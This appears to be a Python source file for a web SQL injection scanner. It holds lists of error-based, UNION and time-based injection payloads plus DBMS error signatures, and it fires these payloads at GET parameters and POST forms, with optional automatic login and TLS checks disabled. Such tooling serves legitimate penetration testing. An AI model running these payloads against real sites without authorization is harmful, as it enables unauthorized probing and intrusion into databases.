import requests
import urllib3
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── Payloads ────────────────────────────────────────────────────────────────────
ERROR_PAYLOADS = [
    "'", "''", "`", "\"",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR 1=1--",
    "' OR 1=1#",
    "\" OR 1=1--",
    "') OR ('1'='1",
    "1' ORDER BY 1--",
    "1' ORDER BY 2--",
    "1' ORDER BY 3--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
]

TIME_PAYLOADS = [
    "' AND SLEEP(3)--",
    "' AND SLEEP(3)#",
    "1; WAITFOR DELAY '0:0:3'--",
    "' OR SLEEP(3)--",
    "\" AND SLEEP(3)--",
]

ERROR_SIGNATURES = [
    "you have an error in your sql syntax",
    "warning: mysql",
    "mysql_num_rows()",
    "mysql_fetch",
    "mysql_result",
    "supplied argument is not a valid mysql",
    "error in your sql syntax",
    "mysql_fetch_array()",
    "mysql_fetch_assoc()",
    "sql syntax",
    "ora-01",
    "oracle error",
    "syntax error",
    "unclosed quotation",
    "microsoft ole db",
    "odbc microsoft access",
    "sqlite_exception",
    "pg_query(",
    "pg_exec(",
    "division by zero",
    "unknown column",
    "sql command not properly ended",
    "column count doesn",
]

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
}

# ── Session builder ──────────────────────────────────────────────────────────────
def build_session(cookies=None, username=None, password=None, login_url=None):
    session = requests.Session()
    session.headers.update(HEADERS)
    session.verify = False

    # Manual cookies
    if cookies:
        for c in cookies.split(";"):
            c = c.strip()
            if "=" in c:
                k, v = c.split("=", 1)
                session.cookies.set(k.strip(), v.strip())

    # Auto login
    if username and password and login_url:
        try:
            r = session.get(login_url, timeout=10)
            soup = BeautifulSoup(r.text, "html.parser")
            form = soup.find("form")
            data = {}
            if form:
                for inp in form.find_all("input"):
                    name = inp.get("name", "")
                    val  = inp.get("value", "")
                    if name:
                        data[name] = val
            # fill creds
            for k in list(data.keys()):
                kl = k.lower()
                if any(x in kl for x in ["user", "email", "login", "name"]):
                    data[k] = username
                elif any(x in kl for x in ["pass", "pwd", "secret"]):
                    data[k] = password

            action = form.get("action", login_url) if form else login_url
            if action and not action.startswith("http"):
                parsed = urlparse(login_url)
                action = f"{parsed.scheme}://{parsed.netloc}{action}"

            session.post(action or login_url, data=data, timeout=10)
        except Exception as e:
            pass

    return session

# ── GET parameter injection ──────────────────────────────────────────────────────
def inject_get(url, param, payload):
    parsed = urlparse(url)
    params = parse_qs(parsed.query, keep_blank_values=True)
    params[param] = [payload]
    new_query = urlencode(params, doseq=True)
    return urlunparse(parsed._replace(query=new_query))

# ── Extract POST forms from page ─────────────────────────────────────────────────
def extract_forms(url, session):
    try:
        r = session.get(url, timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        forms = []
        for form in soup.find_all("form"):
            action = form.get("action", url)
            method = form.get("method", "get").lower()
            if action and not action.startswith("http"):
                parsed = urlparse(url)
                action = f"{parsed.scheme}://{parsed.netloc}{action}"
            inputs = {}
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name", "")
                val  = inp.get("value", "test")
                if name:
                    inputs[name] = val or "test"
            forms.append({"action": action, "method": method, "inputs": inputs})
        return forms
    except Exception:
        return []

# ── Main scan function ───────────────────────────────────────────────────────────
def check_sqli(url, timeout=10, cookies=None, username=None, password=None, login_url=None):
    results = []
    session = build_session(cookies, username, password, login_url)

    # connectivity check
    try:
        orig = session.get(url, timeout=timeout)
        original_len  = len(orig.text)
        original_body = orig.text.lower()
    except requests.exceptions.ConnectionError as e:
        return [{"type": "SQL Injection", "status": "CONNECTION ERROR",
                 "detail": f"Cannot reach target: {str(e)[:120]}", "severity": "INFO"}]
    except requests.exceptions.Timeout:
        return [{"type": "SQL Injection", "status": "TIMEOUT",
                 "detail": "Target did not respond", "severity": "INFO"}]
    except Exception as e:
        return [{"type": "SQL Injection", "status": "ERROR",
                 "detail": str(e)[:120], "severity": "INFO"}]

    found_vuln = False

    # ── 1. GET parameter testing ─────────────────────────────────────────────────
    parsed = urlparse(url)
    get_params = parse_qs(parsed.query, keep_blank_values=True)

    for param in get_params:
        for payload in ERROR_PAYLOADS:
            try:
                test_url = inject_get(url, param, payload)
                resp = session.get(test_url, timeout=timeout)
                body = resp.text.lower()

                for sig in ERROR_SIGNATURES:
                    if sig in body and sig not in original_body:
                        results.append({
                            "type": "SQL Injection",
                            "status": "VULNERABLE",
                            "method": "GET",
                            "parameter": param,
                            "payload": payload,
                            "detail": f"SQL error: '{sig}'",
                            "severity": "CRITICAL",
                            "url": test_url
                        })
                        found_vuln = True
                        break

                if not found_vuln:
                    diff = abs(len(resp.text) - original_len)
                    if diff > 300 and resp.status_code == 200:
                        results.append({
                            "type": "SQL Injection",
                            "status": "POSSIBLE BLIND SQLi",
                            "method": "GET",
                            "parameter": param,
                            "payload": payload,
                            "detail": f"Response length changed by {diff} bytes",
                            "severity": "HIGH",
                            "url": test_url
                        })
                        found_vuln = True

                if found_vuln:
                    break
            except requests.exceptions.RequestException:
                continue

        if found_vuln:
            break

    # ── 2. Time-based blind SQLi (GET) ───────────────────────────────────────────
    if not found_vuln and get_params:
        param = list(get_params.keys())[0]
        for payload in TIME_PAYLOADS:
            try:
                test_url = inject_get(url, param, payload)
                start = time.time()
                session.get(test_url, timeout=15)
                elapsed = time.time() - start
                if elapsed >= 2.5:
                    results.append({
                        "type": "SQL Injection",
                        "status": "VULNERABLE (Time-Based Blind)",
                        "method": "GET",
                        "parameter": param,
                        "payload": payload,
                        "detail": f"Response delayed {elapsed:.1f}s — time-based blind SQLi",
                        "severity": "CRITICAL",
                        "url": test_url
                    })
                    found_vuln = True
                    break
            except requests.exceptions.RequestException:
                continue

    # ── 3. POST form testing ─────────────────────────────────────────────────────
    if not found_vuln:
        forms = extract_forms(url, session)
        for form in forms:
            if form["method"] != "post":
                continue
            for field in form["inputs"]:
                for payload in ERROR_PAYLOADS[:8]:
                    try:
                        data = dict(form["inputs"])
                        data[field] = payload
                        resp = session.post(form["action"], data=data, timeout=timeout)
                        body = resp.text.lower()

                        for sig in ERROR_SIGNATURES:
                            if sig in body and sig not in original_body:
                                results.append({
                                    "type": "SQL Injection",
                                    "status": "VULNERABLE",
                                    "method": "POST",
                                    "parameter": field,
                                    "payload": payload,
                                    "detail": f"SQL error in POST form: '{sig}'",
                                    "severity": "CRITICAL",
                                    "url": form["action"]
                                })
                                found_vuln = True
                                break

                        if found_vuln:
                            break
                    except requests.exceptions.RequestException:
                        continue
                if found_vuln:
                    break
            if found_vuln:
                break

    if not results:
        tested = len(get_params)
        results.append({
            "type": "SQL Injection",
            "status": "NOT DETECTED",
            "detail": f"Tested {tested} GET param(s) + POST forms with {len(ERROR_PAYLOADS)} payloads + time-based",
            "severity": "LOW"
        })

    return results